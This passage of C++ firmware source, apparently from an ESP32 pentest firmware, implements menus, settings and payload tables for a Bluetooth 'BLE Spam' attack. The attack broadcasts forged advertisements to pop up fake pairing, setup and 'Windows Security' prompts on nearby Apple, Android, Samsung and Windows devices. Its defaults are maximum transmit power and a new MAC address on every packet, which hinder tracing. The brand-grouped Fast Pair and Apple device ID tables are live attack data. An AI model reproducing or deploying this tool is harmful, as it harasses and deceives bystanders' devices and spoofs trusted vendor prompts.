        for (uint8_t i = 0; i < count && i < BLE_SPAM_MAX_CUSTOM_NAMES; i++) {
            char key[8];
            snprintf(key, sizeof(key), "n%d", i);
            String val = prefs.getString(key, "");
            if (val.length() > 0) names.push_back(val);
        }
        prefs.end();
    }
#endif
    return names;
}

static void bleSpamSaveCustomNames(const char *ns, const std::vector<String> &names) {
#if defined(BLE_SPAM_HAS_PREFERENCES)
    Preferences prefs;
    if (prefs.begin(ns, false)) {
        prefs.putUChar("count", (uint8_t)names.size());
        for (size_t i = 0; i < names.size() && i < BLE_SPAM_MAX_CUSTOM_NAMES; i++) {
            char key[8];
            snprintf(key, sizeof(key), "n%d", (int)i);
            prefs.putString(key, names[i]);
        }
        prefs.end();
    }
#endif
}

static String bleSpamSwiftPairName = "";
static String bleSpamBeaconName = "";

enum BleSpamTxPower { BLE_SPAM_TX_MAX, BLE_SPAM_TX_HIGH, BLE_SPAM_TX_MEDIUM, BLE_SPAM_TX_LOW };

enum BleSpamMacRandMode {
    BLE_SPAM_MAC_OFF,
    BLE_SPAM_MAC_EVERY_PACKET,
    BLE_SPAM_MAC_EVERY_2,
    BLE_SPAM_MAC_EVERY_3,
    BLE_SPAM_MAC_EVERY_5,
    BLE_SPAM_MAC_EVERY_10,
    BLE_SPAM_MAC_EVERY_25,
    BLE_SPAM_MAC_EVERY_50
};

struct BleSpamAttackOption {
    BleSpamAttackType type;
    const char *label;
};

struct BleSpamConfig {
    uint32_t adv_ms = 5;
    uint32_t gap_ms = 5;
    BleSpamTxPower tx_power = BLE_SPAM_TX_MAX;
    BleSpamMacRandMode mac_rand_mode = BLE_SPAM_MAC_EVERY_PACKET;
};

struct BleSpamSelection {
    BleSpamAttackType attack_type = BLE_SPAM_ATTACK_ANDROID_ALERT;
    int device_index = 0;
    // Non-empty only in Scan & Target mode: name/MAC of the scanned device.
    // Advertisements are broadcast, so the target is used to pick the matching
    // popup profile; it is also shown in the config/run screens.
    String target_label = "";
};

struct BleSpamListState {
    int cursor = 0;
    int scroll = 0;
    bool redraw = true;
};

struct BleSpamRunState {
    bool adv_active = false;
    uint32_t next_send_ms = 0;
    uint32_t adv_stop_ms = 0;
    uint32_t packet_counter = 0;
    uint32_t sent_count = 0;
    uint32_t window_start_ms = 0;
    uint32_t window_packets = 0;
    float pkt_s = 0.0f;
    bool mac_initialized = false;
    BleSpamTxPower applied_power = BLE_SPAM_TX_MAX;
    BleSpamAttackType cached_type = BLE_SPAM_ATTACK_ANDROID_ALERT;
    int cached_device_index = -1;
    bool cached_valid = false;
    BLEAdvertisementData cached_advertisement;
    BLEAdvertisementData working_advertisement;
};

struct BleSpamEditState {
    bool editing = false;
    int edit_row = 0;
    uint32_t adv_backup = 0;
    uint32_t gap_backup = 0;
    BleSpamTxPower tx_backup = BLE_SPAM_TX_MAX;
    BleSpamMacRandMode mac_backup = BLE_SPAM_MAC_EVERY_PACKET;
};

struct BleSpamListMetrics {
    int list_x = 0;
    int list_y = 0;
    int list_w = 0;
    int list_h = 0;
    int row_h = 0;
    int visible_rows = 0;
    int footer_y = 0;
};

static const uint32_t BLE_SPAM_STATS_UPDATE_MS = 500;
static const uint32_t BLE_SPAM_BLINK_MS = 250;

static const BleSpamAttackOption BLE_SPAM_ATTACK_OPTIONS[] = {
    {BLE_SPAM_ATTACK_APPLE_PAIRING,         "Apple Pairing Prompt" },
    {BLE_SPAM_ATTACK_APPLE_ACTION,          "Apple Action Modal"   },
    {BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE, "Apple Not Your Device"},
    {BLE_SPAM_ATTACK_ANDROID_ALERT,         "Android Device Alert" },
    {BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR,    "Windows Swift Pair"   },
    {BLE_SPAM_ATTACK_SAMSUNG,               "Samsung BLE Spam"     },
    {BLE_SPAM_ATTACK_BLE_BEACON,            "BLE Beacon Spam"      }
};

struct BleSpamAppleDevice {
    const char *ui_name;
    const char *payload_name;
};

// ProximityPair (Apple Pairing / Not Your Device) device list, ported from the
// current Flipper Zero ble_spam app's apple_devices table.
struct AppleProximityDevice {
    const char *name;
    uint16_t device_id;
};

static const AppleProximityDevice APPLE_PROXIMITY_DEVICES[] = {
    {"AirPods Pro",               0x0E20},
    {"AirPods Pro 2nd Gen",       0x1420},
    {"AirPods Pro 2nd Gen USB-C", 0x2420},
    {"AirPods 4 ANC",             0x2820},
    {"AirPods 4",                 0x2920},
    {"AirPods Max USB-C",         0x2B20},
    {"Beats Powerbeats Pro 2",    0x2C20},
    {"Beats Solo 3",              0x0620},
    {"AirPods Max",               0x0A20},
    {"Beats Flex",                0x1020},
    {"AirTag",                    0x0055},
    {"Hermes AirTag",             0x0030},
    {"AirPods",                   0x0220},
    {"AirPods 2nd Gen",           0x0F20},
    {"AirPods 3rd Gen",           0x1320},
    {"Powerbeats 3",              0x0320},
    {"Powerbeats Pro",            0x0B20},
    {"Beats Solo Pro",            0x0C20},
    {"Beats Studio Buds",         0x1120},
    {"Beats X",                   0x0520},
    {"Beats Studio 3",            0x0920},
    {"Beats Studio Pro",          0x1720},
    {"Beats Fit Pro",             0x1220},
    {"Beats Studio Buds+",        0x1620},
    {"Beats Solo 4",              0x2520},
    {"Beats Solo Buds",           0x2620},
    {"Powerbeats Fit",            0x2F20},
};
static const int APPLE_PROXIMITY_DEVICE_COUNT =
    sizeof(APPLE_PROXIMITY_DEVICES) / sizeof(APPLE_PROXIMITY_DEVICES[0]);

static const BleSpamAppleDevice BLE_SPAM_APPLE_ACTION_DEVICES[] = {
    {"Apple TV Setup",      "AppleTV Setup"     },
    {"Setup New Phone",     "Setup New Phone"   },
    {"Transfer Number",     "Transfer Number"   },
    {"TV Color Balance",    "TV Color Balance"  },
    {"Apple Vision Pro",    "Apple Vision Pro"  },
    {"Apple TV Connecting", "AppleTV Connecting"},
    {"Apple TV Audio Sync", "AppleTV Audio Sync"},
    {"Setup New Apple TV",  "Setup New AppleTV" },
    {"HomePod Setup",       "HomePod Setup"     },
    {"HomeKit Apple TV",    "HomeKit AppleTV"   },
    {"Pair Apple TV",       "Pair AppleTV"      },
    {"Setup New iPad",      "Setup New iPad"    }
};

// Android brand profiles. The enum value is the index in BLE_SPAM_ANDROID_DEVICES.
// Each brand sends its own Fast Pair model IDs plus vendor-specific payloads
// where available (Samsung EasySetup, Xiaomi Quick Connect, vivo/iQOO TWS).
enum BleSpamAndroidBrand {
    ANDROID_BRAND_ALL = 0, // mix every brand + Samsung/Xiaomi/vivo payloads
    ANDROID_BRAND_SAMSUNG,
    ANDROID_BRAND_PIXEL,
    ANDROID_BRAND_XIAOMI,
    ANDROID_BRAND_REDMI,
    ANDROID_BRAND_POCO,
    ANDROID_BRAND_REALME,
    ANDROID_BRAND_OPPO,
    ANDROID_BRAND_ONEPLUS,
    ANDROID_BRAND_VIVO,
    ANDROID_BRAND_IQOO,
    ANDROID_BRAND_NOKIA,
    ANDROID_BRAND_TECNO,
    ANDROID_BRAND_ALCATEL,
    ANDROID_BRAND_ZTE,
    ANDROID_BRAND_MOTOROLA,
    ANDROID_BRAND_NOTHING,
    ANDROID_BRAND_HONOR,
    ANDROID_BRAND_SONY,
    ANDROID_BRAND_JBL,
    ANDROID_BRAND_BOSE,
    ANDROID_BRAND_ANKER,
    ANDROID_BRAND_LG,
    ANDROID_BRAND_GENERIC,
    ANDROID_BRAND_COUNT
};

static const char *BLE_SPAM_ANDROID_DEVICES[ANDROID_BRAND_COUNT] = {
    "All Brands (Random)", "Samsung",        "Google Pixel",   "Xiaomi",         "Redmi",
    "POCO",                "Realme",         "OPPO",           "OnePlus",        "Vivo",
    "iQOO",                "Nokia",          "Tecno / Infinix","Alcatel / TCL",  "ZTE / Nubia",
    "Motorola",            "Nothing",        "Honor / Huawei", "Sony",           "JBL",
    "Bose",                "Anker / soundcore", "LG",          "Generic Android"
};

// Google Fast Pair model IDs grouped by phone/audio brand. A valid Fast Pair
// model ID makes Android (with Google Play Services) show the "New device
// nearby" popup; selecting a brand picks that brand's models.
static const uint32_t BLE_SPAM_FP_PIXEL[] = {
    0x0582FD, 0x92BBBD, 0x000006, 0x8D5B67, 0x8B66AB, 0x9ADB11,
    0xC8E228, 0xD87A3E, 0x567679, 0x989D0A, 0xE64CC6, 0xDA9B43
};
static const uint32_t BLE_SPAM_FP_SAMSUNG[] = {
    0x0577B1, 0x05A9BC, 0x06AE20, 0x915CFA, 0x89BAD5, 0x8E1996,
    0xA8CAAD, 0x8D16EA, 0x9D7D42, 0xE4E457, 0x99F098, 0x00000C
};
static const uint32_t BLE_SPAM_FP_XIAOMI[] = {0xDEEA86};
static const uint32_t BLE_SPAM_FP_REDMI[] = {0xD90617, 0xC8C641, 0x612907};
static const uint32_t BLE_SPAM_FP_POCO[] = {0xE6E8B8};
static const uint32_t BLE_SPAM_FP_REALME[] = {0x8C6B6A, 0x8CD10F, 0xD8F4E8, 0xD5C6CE};
static const uint32_t BLE_SPAM_FP_OPPO[] = {0x06C197};
static const uint32_t BLE_SPAM_FP_ONEPLUS[] = {0xE07634, 0xF1A234};
static const uint32_t BLE_SPAM_FP_NOKIA[] = {0xA8A00E, 0x6B9304, 0x8BB0A0};
// Tecno/Infinix belong to Transsion; oraimo is the same vendor family.
static const uint32_t BLE_SPAM_FP_TECNO[] = {0x6B8C65, 0xA8845A, 0x21A04E, 0x614199, 0x99D7EA};
// Alcatel is TCL; use TCL MOVEAUDIO Fast Pair models.
static const uint32_t BLE_SPAM_FP_ALCATEL[] = {0x02E2A9, 0x9128CB};
static const uint32_t BLE_SPAM_FP_MOTOROLA[] = {0x03C99C, 0x9A408A, 0xD5B5F7};
static const uint32_t BLE_SPAM_FP_NOTHING[] = {0xE6B2D4, 0x9B4B6A, 0xDEE8C0};
static const uint32_t BLE_SPAM_FP_HONOR[] = {0xE57B57}; // "Super Device"
static const uint32_t BLE_SPAM_FP_SONY[] = {
    0xD446A7, 0x2D7A23, 0x8A8F23, 0xE5B4B0, 0x5C7CDC, 0x9CB5F3, 0xD8F3BA,
    0x5CC938, 0x5CC90A, 0x5CC91E, 0x5CC932, 0x5CC93C, 0x5CC940, 0x0DC95C,
    0x01EEB4, 0x058D08, 0x07A41C, 0x1E955B, 0x917E46, 0x1F181A
};
static const uint32_t BLE_SPAM_FP_JBL[] = {
    0xF52494, 0x718FA4, 0x821F66, 0x02D886, 0x02DD4F, 0x02F637, 0x038CC7,
    0x04ACFC, 0x04AFB8, 0x054B2D, 0x05C452, 0x0660D7, 0x05A963, 0xF00200,
    0x0102F0, 0xF00209, 0x0103F0, 0x0903F0
};
static const uint32_t BLE_SPAM_FP_BOSE[] = {
    0xF00000, 0x0100F0, 0x0000F0, 0xCD8256, 0xA7E52B, 0xDF9BA4, 0x5BACD6, 0x8A31B7
};
static const uint32_t BLE_SPAM_FP_ANKER[] = {
    0x008F7D, 0x06D8FC, 0x72FB00, 0xCB529D, 0x9CB881, 0xE020C1, 0xCB2FE7, 0xDEDD6F, 0xDA0F83
};
static const uint32_t BLE_SPAM_FP_LG[] = {
    0x001000, 0xF00300, 0x0003F0, 0xF00301, 0x0103F0, 0xF00305, 0x0503F0,
    0xF00309, 0x0903F0, 0x91BD38, 0x9AEEA4, 0xD6C195, 0x9CD0F3, 0x5C4A7E,
    0xDB8AC7, 0x92255E, 0x625740, 0x8E14D7, 0xD69B2B
};
#define BLE_SPAM_FP_COUNT(a) ((int)(sizeof(a) / sizeof((a)[0])))

// vivo / iQOO TWS model IDs (manufacturer data 0x0837 + service UUID 0x8486).
// Values above 254 use the extended encoding (payload[13]=0xFF, [16..17]=LE model).
static const uint16_t BLE_SPAM_VIVO_MODELS[] = {
    0,   1,   16,  17,  28,  29,  32,  33,  48,  49,  60,  61,  64,  65,  72,  73,
    112, 113, 120, 121, 128, 129, 156, 157, 158, 168, 169, 170, 192, 193, 194, 196,
    197, 204, 205, 206, 256, 257, 260, 261, 272, 273, 274, 275, 276, 277, 278
};
static const uint16_t BLE_SPAM_IQOO_MODELS[] = {68, 69, 96, 97, 98};
static const char *BLE_SPAM_VIVO_GAMEPADS[] = {"vivo_a1b2c3", "vivo_3f9a2c", "vivo_00ff11"};
static const char *BLE_SPAM_IQOO_GAMEPADS[] = {"iQOO_a1b2c3d", "iQOO_9f8e7d6", "iQOO_iGP2031"};

// Windows: versions 0..6, then Random / All, then fun presets, then saved custom
// names, then "+ Add New Custom Name".
// Win 10/11 get Swift Pair popups; Win 8/8.1 have BLE but no Swift Pair (the
// device shows up in the Bluetooth device list); Win XP/Vista/7 have no native
// BLE at all, so those entries only emit a named BLE beacon.
static const char *BLE_SPAM_WINDOWS_VERSIONS[] = {
    "Win 11 SwiftPair", "Win 10 SwiftPair", "Win 8.1 BLE list", "Win 8 BLE list",
    "Win 7 (no BLE)",   "Win Vista (no BLE)", "Win XP (no BLE)"
};
#define BLE_SPAM_WINDOWS_VERSION_COUNT ((int)(sizeof(BLE_SPAM_WINDOWS_VERSIONS) / sizeof(BLE_SPAM_WINDOWS_VERSIONS[0])))
#define BLE_SPAM_WINDOWS_RANDOM_IDX BLE_SPAM_WINDOWS_VERSION_COUNT

static const char *BLE_SPAM_WIN11_NAMES[] = {
    "Windows 11 PC", "Surface Pro 11", "Surface Laptop 7", "Surface Headphones 2",
    "Surface Pen 2", "Xbox Controller", "Windows 11 Update", "Windows Security",
    "Surface Earbuds", "Microsoft Modern Mouse"
};
static const char *BLE_SPAM_WIN10_NAMES[] = {
    "Windows 10 PC", "Surface Pro 7", "Surface Laptop 3", "Surface Earbuds",
    "Surface Headphones", "Surface Mobile Mouse", "Microsoft Arc Mouse",
    "Windows Update", "Surface Go 3", "Microsoft Bluetooth Keyboard"
};
static const char *BLE_SPAM_WIN81_NAMES[] = {
    "Windows 8.1 PC", "Windows 8.1 Tablet", "BT Keyboard", "BT Mouse", "Windows 8.1 Phone"
};
static const char *BLE_SPAM_WIN8_NAMES[] = {"Windows 8 PC", "Windows 8 Tablet", "BT Keyboard", "BT Mouse"};
static const char *BLE_SPAM_WIN7_NAMES[] = {"Windows 7 PC", "Windows 7 Laptop", "BT Keyboard", "BT Mouse"};
static const char *BLE_SPAM_WINVISTA_NAMES[] = {"Windows Vista PC", "Windows Vista Laptop", "BT Keyboard"};
static const char *BLE_SPAM_WINXP_NAMES[] = {"Windows XP PC", "Windows XP Laptop", "BT Keyboard"};

static const char *BLE_SPAM_WINDOWS_PRESETS[] = {
    "Generic Swift Pair",
    "Never Gonna Give You Up",
    "Bill Nye's iPhone",
    "Skibidi Toilet",
    "67",
    "FBI Surveillance Van"
};

// BLE Beacon: indices 0..N are presets, then Random / All, then saved custom names, then Add New
static const char *BLE_SPAM_BEACON_PRESETS[] = {
    "NeverGonnaGiveYoUp", "Bill Nye's iPhone", "Skibidi Toilet", "67", "FBISurveillanceVan"
};
static const char *BLE_SPAM_SAMSUNG_DEVICES[] = {
    "Galaxy Buds", "Galaxy Watch", "Generic Samsung", "Random / All"
};

// Special sentinel indices
#define BLE_SPAM_SAMSUNG_GENERIC_IDX 2
#define BLE_SPAM_SAMSUNG_RANDOM_IDX 3

static const char *bleSpamTxPowerLabel(BleSpamTxPower level) {
    switch (level) {
        case BLE_SPAM_TX_MAX: return "MAX";
        case BLE_SPAM_TX_HIGH: return "HIGH";
        case BLE_SPAM_TX_MEDIUM: return "MEDIUM";
        case BLE_SPAM_TX_LOW: return "LOW";
        default: return "MAX";
    }
}

static const char *bleSpamMacRandLabel(BleSpamMacRandMode mode) {
    switch (mode) {
        case BLE_SPAM_MAC_OFF: return "Off";
        case BLE_SPAM_MAC_EVERY_PACKET: return "Every Packet";
        case BLE_SPAM_MAC_EVERY_2: return "Every 2 Packets";
        case BLE_SPAM_MAC_EVERY_3: return "Every 3 Packets";
        case BLE_SPAM_MAC_EVERY_5: return "Every 5 Packets";
        case BLE_SPAM_MAC_EVERY_10: return "Every 10 Packets";
        case BLE_SPAM_MAC_EVERY_25: return "Every 25 Packets";
        case BLE_SPAM_MAC_EVERY_50: return "Every 50 Packets";
        default: return "Every Packet";
    }
}

static uint32_t bleSpamMacRandDivisor(BleSpamMacRandMode mode) {
    switch (mode) {
        case BLE_SPAM_MAC_EVERY_PACKET: return 1;
        case BLE_SPAM_MAC_EVERY_2: return 2;
        case BLE_SPAM_MAC_EVERY_3: return 3;
        case BLE_SPAM_MAC_EVERY_5: return 5;
        case BLE_SPAM_MAC_EVERY_10: return 10;
        case BLE_SPAM_MAC_EVERY_25: return 25;
        case BLE_SPAM_MAC_EVERY_50: return 50;
        default: return 0;
    }
}

static uint32_t bleSpamClampMs(uint32_t ms) {
    if (ms < 1) return 1;
    if (ms > 10000) return 10000;
    return ms;
}

static BleSpamTxPower bleSpamClampTxPower(uint8_t value) {
    if (value > BLE_SPAM_TX_LOW) return BLE_SPAM_TX_MAX;
    return static_cast<BleSpamTxPower>(value);
}

static BleSpamMacRandMode bleSpamClampMacMode(uint8_t value) {
    if (value > BLE_SPAM_MAC_EVERY_50) return BLE_SPAM_MAC_EVERY_PACKET;
    return static_cast<BleSpamMacRandMode>(value);
}

static BleSpamConfig bleSpamLoadConfig() {
    BleSpamConfig config;
#if defined(BLE_SPAM_HAS_PREFERENCES)
    Preferences prefs;
    if (prefs.begin("ble_spam", false)) {
        uint8_t tx_init = prefs.getUChar("tx_init", 0);
        if (tx_init == 0) {
            config.adv_ms = 5;
            config.gap_ms = 5;
            config.mac_rand_mode = BLE_SPAM_MAC_EVERY_PACKET;
            config.tx_power = BLE_SPAM_TX_MAX;
            prefs.putUInt("adv_ms", config.adv_ms);
            prefs.putUInt("gap_ms", config.gap_ms);
            prefs.putUChar("mac_rand", static_cast<uint8_t>(config.mac_rand_mode));
            prefs.putUChar("tx_power", static_cast<uint8_t>(config.tx_power));
            prefs.putUChar("tx_init", 1);
        } else {
            config.adv_ms = bleSpamClampMs(prefs.getUInt("adv_ms", config.adv_ms));
            config.gap_ms = bleSpamClampMs(prefs.getUInt("gap_ms", config.gap_ms));
            config.mac_rand_mode = bleSpamClampMacMode(prefs.getUChar("mac_rand", config.mac_rand_mode));
            config.tx_power = bleSpamClampTxPower(prefs.getUChar("tx_power", config.tx_power));
        }
        prefs.end();
    }
#endif
    return config;
}

static void bleSpamSaveConfig(const BleSpamConfig &config) {
#if defined(BLE_SPAM_HAS_PREFERENCES)
    Preferences prefs;
    if (prefs.begin("ble_spam", false)) {
        prefs.putUInt("adv_ms", bleSpamClampMs(config.adv_ms));
        prefs.putUInt("gap_ms", bleSpamClampMs(config.gap_ms));
        prefs.putUChar("tx_power", static_cast<uint8_t>(config.tx_power));
        prefs.putUChar("mac_rand", static_cast<uint8_t>(config.mac_rand_mode));
        prefs.putUChar("tx_init", 1);
        prefs.end();
    }
#endif
}

static uint32_t bleSpamMsStep(uint32_t ms) {
    // <= (not <) so stepping away from 20 in either direction uses step 1 —
    // otherwise decrementing from exactly 20 used the 10-199 bracket's step
    // (10) and jumped straight to 10, skipping 11-19, while incrementing from
    // 19 stayed on step 1. Keeps the whole 10-20 range at increments of 1.
    if (ms <= 20) return 1;
    if (ms < 200) return 10;
    if (ms < 1000) return 50;
    return 500;
}

static uint32_t bleSpamAdjustMs(uint32_t ms, int direction) {
    if (direction == 0) return ms;
    uint32_t step = bleSpamMsStep(ms);
    int32_t next = static_cast<int32_t>(ms) + direction * static_cast<int32_t>(step);
    if (next < 1) next = 1;
    if (next > 10000) next = 10000;
    return static_cast<uint32_t>(next);
}

static BleSpamListMetrics bleSpamGetListMetrics(int footerLines) {
    BleSpamListMetrics metrics;
#ifdef MONOCHROME_DISPLAY
    // 128x64 1-bit layout: 6x16 title at y=13..28, two 6x16 rows at y=31..46 and y=48..63.
    (void)footerLines;
    metrics.list_x = 4;
    metrics.list_y = 31;
    metrics.list_w = tftWidth - 8;
    metrics.footer_y = 56;
    metrics.list_h = 33;
    metrics.row_h = 17;
    metrics.visible_rows = 2;
    return metrics;
#else
    metrics.list_x = 10;
    metrics.list_y = BORDER_PAD_Y + FM * LH + 4;
    metrics.list_w = tftWidth - 20;
    int footer_h = footerLines * (FP * LH + 4);
    metrics.footer_y = tftHeight - footer_h - 10;
    metrics.list_h = metrics.footer_y - metrics.list_y - 2;
    metrics.row_h = max(12, FP * LH + 4);
    metrics.visible_rows = max(1, metrics.list_h / metrics.row_h);
    return metrics;
#endif
}

static String bleSpamTruncateText(const String &text, int maxWidth) {
    if (tft.textWidth(text.c_str()) <= maxWidth) return text;

    String trimmed = text;
    const String ellipsis = "...";
    int maxTextWidth = maxWidth - tft.textWidth(ellipsis.c_str());
    if (maxTextWidth <= 0) return ellipsis;

    while (trimmed.length() > 0 && tft.textWidth(trimmed.c_str()) > maxTextWidth) {
        trimmed.remove(trimmed.length() - 1);
    }
    return trimmed + ellipsis;
}

static String bleSpamMakeTitle(const String &title) {
#ifdef MONOCHROME_DISPLAY
    // The monochrome header fits the title itself (it also reserves room for the right-hand counter).
    return title;
#else
    tft.setTextSize(FP);
    int maxWidth = tftWidth - 2 * BORDER_PAD_X;
    return bleSpamTruncateText(title, maxWidth);
#endif
}

#ifdef MONOCHROME_DISPLAY
// ---------------------------------------------------------------------------
// 128x64 1-bit OLED layout helpers. The SSD1306 has no grey levels: any colour
// other than pure white/black is dithered into unreadable dots, so every BLE
// Spam screen uses only priColor/bgColor and the 6x8 font (FP).
//   y=0..12   status bar (drawn by drawStatusBar)
//   y=14..21  title (left) + optional counter / indicator (right)
//   y=24..52  content (rows are 9 px tall with a 1 px gap, pitch 10)
//   y=55..62  footer hint
// ---------------------------------------------------------------------------
static constexpr int BLE_SPAM_MONO_TITLE_Y = 13;  // 6x16 condensed title: y=13..28
static constexpr int BLE_SPAM_MONO_ROW_X = 4;
static constexpr int BLE_SPAM_MONO_ROW_PITCH = 9; // 8 px glyph + 1 px gap
static constexpr int BLE_SPAM_MONO_FOOTER_Y = 56; // 6x8 footer: y=56..63

static String bleSpamMonoFit(const String &text, int maxWidth) {
    int maxChars = maxWidth / (LW * FP);
    if (maxChars < 1) maxChars = 1;
    if ((int)text.length() <= maxChars) return text;
    if (maxChars <= 3) return text.substring(0, maxChars);
    return text.substring(0, maxChars - 3) + "...";
}

static void bleSpamMonoHeader(const String &title, const String &right = "", bool clear = false) {
    if (clear) {
        tft.fillScreen(bruceConfig.bgColor);
        drawStatusBar();
    }
    tft.fillRect(0, BLE_SPAM_MONO_TITLE_Y, tftWidth, LH * 2, bruceConfig.bgColor);
    tft.setTextSizeXY(1, 2); // 6x16 condensed title
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    int rightW = right.length() ? (right.length() * LW * FP + 4) : 0;
    String t = title;
    t.toUpperCase();
    tft.drawString(bleSpamMonoFit(t, tftWidth - 6 - rightW), 3, BLE_SPAM_MONO_TITLE_Y, 1);
    tft.setTextSize(FP);
    if (right.length()) {
        tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
        tft.drawRightString(right, tftWidth - 3, BLE_SPAM_MONO_TITLE_Y + 4, 1);
    }
}

static void bleSpamMonoFooter(const String &text) {
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.fillRect(0, BLE_SPAM_MONO_FOOTER_Y, tftWidth, LH * FP, bruceConfig.bgColor);
    tft.drawCentreString(bleSpamMonoFit(text, tftWidth - 6), tftWidth / 2, BLE_SPAM_MONO_FOOTER_Y, 1);
}

// One 6x8 row: inverted bar when selected, plain text otherwise.
static void bleSpamMonoRow(int y, const String &text, bool selected, bool centered = false) {
    uint16_t bg = selected ? bruceConfig.priColor : bruceConfig.bgColor;
    uint16_t fg = selected ? bruceConfig.bgColor : bruceConfig.priColor;
    tft.fillRect(BLE_SPAM_MONO_ROW_X, y, tftWidth - 8, LH * FP, bg);
    tft.setTextSize(FP);
    tft.setTextColor(fg, bg);
    String line = bleSpamMonoFit(text, (tftWidth - 8) - 6);
    if (centered) tft.drawCentreString(line, tftWidth / 2, y, 1);
    else tft.drawString(line, BLE_SPAM_MONO_ROW_X + 3, y, 1);
}

// Tall 6x16 row for the two-row selection lists (same look as Bruce's mono option lists).
static void bleSpamMonoBigRow(int y, const String &text, bool selected) {
    const int h = LH * 2;
    uint16_t bg = selected ? bruceConfig.priColor : bruceConfig.bgColor;
    uint16_t fg = selected ? bruceConfig.bgColor : bruceConfig.priColor;
    tft.fillRect(BLE_SPAM_MONO_ROW_X, y, tftWidth - 8, h, bg);
    tft.setTextSizeXY(1, 2);
    tft.setTextColor(fg, bg);
    tft.drawString(bleSpamMonoFit(text, (tftWidth - 8) - 6), BLE_SPAM_MONO_ROW_X + 3, y, 1);
    tft.setTextSize(FP);
}

// Label on the left, value right-aligned on the same 6x8 row (config / running screens).
static void bleSpamMonoKeyValueRow(int y, const String &label, const String &value, bool selected) {
    uint16_t bg = selected ? bruceConfig.priColor : bruceConfig.bgColor;
    uint16_t fg = selected ? bruceConfig.bgColor : bruceConfig.priColor;
    tft.fillRect(BLE_SPAM_MONO_ROW_X, y, tftWidth - 8, LH * FP, bg);
    tft.setTextSize(FP);
    tft.setTextColor(fg, bg);
    tft.drawString(label, BLE_SPAM_MONO_ROW_X + 3, y, 1);
    tft.drawRightString(value, BLE_SPAM_MONO_ROW_X + (tftWidth - 8) - 3, y, 1);
}

// Short MAC-random labels that fit next to their row label on a 128 px row.
static const char *bleSpamMacRandLabelShort(BleSpamMacRandMode mode) {
    switch (mode) {
        case BLE_SPAM_MAC_OFF: return "Off";
        case BLE_SPAM_MAC_EVERY_PACKET: return "Every 1";
        case BLE_SPAM_MAC_EVERY_2: return "Every 2";
        case BLE_SPAM_MAC_EVERY_3: return "Every 3";
        case BLE_SPAM_MAC_EVERY_5: return "Every 5";
        case BLE_SPAM_MAC_EVERY_10: return "Every 10";
        case BLE_SPAM_MAC_EVERY_25: return "Every 25";
        case BLE_SPAM_MAC_EVERY_50: return "Every 50";
        default: return "?";
    }
}

static const char *BLE_SPAM_FOOTER_LIST = "SEL=OK  ESC=Back";
static const char *BLE_SPAM_FOOTER_RUN = "SEL=Edit  ESC=Stop";
static const char *BLE_SPAM_FOOTER_EDIT = "SEL=Set  ESC=Cancel";
#else
static const char *BLE_SPAM_FOOTER_LIST = "Click=Select  ESC=Back";
static const char *BLE_SPAM_FOOTER_RUN = "Click=Edit  ESC=Stop";
static const char *BLE_SPAM_FOOTER_EDIT = "Click=Edit  ESC=Stop";
#endif

static void bleSpamEnsureScroll(BleSpamListState &state, int itemCount, int visibleRows) {
    if (itemCount <= visibleRows) {
        state.scroll = 0;
        return;
    }
    if (state.cursor < state.scroll) state.scroll = state.cursor;
    if (state.cursor >= state.scroll + visibleRows) state.scroll = state.cursor - visibleRows + 1;
}

static void bleSpamRenderList(
    const String &title, int itemCount, const BleSpamListState &state, const BleSpamListMetrics &metrics,
    const std::function<const char *(int)> &labelFn, const char *footer, bool fullRedraw
) {
#ifdef MONOCHROME_DISPLAY
    (void)footer; // the two tall rows use the full height below the title
    // Redraw title + "cursor/total" counter on every list update.
    bleSpamMonoHeader(title, String(state.cursor + 1) + "/" + String(itemCount), fullRedraw);
    tft.fillRect(metrics.list_x, metrics.list_y, metrics.list_w, metrics.list_h, bruceConfig.bgColor);
    for (int row = 0; row < metrics.visible_rows; row++) {
        int idx = state.scroll + row;
        int row_y = metrics.list_y + row * metrics.row_h;
        if (idx >= itemCount) {
            tft.fillRect(metrics.list_x, row_y, metrics.list_w, LH * 2, bruceConfig.bgColor);
            continue;
        }
        bool selected = (idx == state.cursor);
        String line = String(selected ? ">" : " ") + " " + labelFn(idx);
        bleSpamMonoBigRow(row_y, line, selected);
    }
    return;
#else
    if (fullRedraw) drawMainBorderWithTitle(bleSpamMakeTitle(title));

    tft.setTextSize(FP);
    tft.fillRect(metrics.list_x, metrics.list_y, metrics.list_w, metrics.list_h, bruceConfig.bgColor);

    for (int row = 0; row < metrics.visible_rows; row++) {
        int idx = state.scroll + row;
        int row_y = metrics.list_y + row * metrics.row_h;
        tft.fillRect(metrics.list_x, row_y, metrics.list_w, metrics.row_h, bruceConfig.bgColor);

        if (idx >= itemCount) continue;

        bool selected = (idx == state.cursor);
        uint16_t bg = selected ? bruceConfig.priColor : bruceConfig.bgColor;
        uint16_t fg = selected ? bruceConfig.bgColor : bruceConfig.priColor;

        tft.fillRect(metrics.list_x, row_y, metrics.list_w, metrics.row_h, bg);
        tft.setTextColor(fg, bg);

        String line = String(selected ? "> " : "  ") + labelFn(idx);
        line = bleSpamTruncateText(line, metrics.list_w - 6);
        tft.drawString(line, metrics.list_x + 4, row_y + 2, 1);
    }

    if (footer != nullptr) {
        tft.setTextColor(TFT_DARKGREY, bruceConfig.bgColor);
        tft.fillRect(8, metrics.footer_y, tftWidth - 16, FP * LH, bruceConfig.bgColor);
        tft.drawCentreString(footer, tftWidth / 2, metrics.footer_y + 2, 1);
    }
#endif
}

static int bleSpamListLoop(
    const String &title, int itemCount, int initialIndex, const std::function<const char *(int)> &labelFn,
    const char *footer
) {
    if (itemCount <= 0) return -1;

    BleSpamListState state;
    state.cursor = (initialIndex >= 0 && initialIndex < itemCount) ? initialIndex : 0;
    state.scroll = 0;
    state.redraw = true;

    BleSpamListMetrics metrics = bleSpamGetListMetrics(1);
    bleSpamEnsureScroll(state, itemCount, metrics.visible_rows);
    bool layoutDrawn = false;

    while (true) {
        if (state.redraw) {
            bleSpamRenderList(title, itemCount, state, metrics, labelFn, footer, !layoutDrawn);
            layoutDrawn = true;
            state.redraw = false;
        }

        if (EscPress && PrevPress) EscPress = false;
        if (check(EscPress)) return -1;

        if (check(NextPress)) {
            state.cursor = (state.cursor + 1) % itemCount;
            bleSpamEnsureScroll(state, itemCount, metrics.visible_rows);
            state.redraw = true;
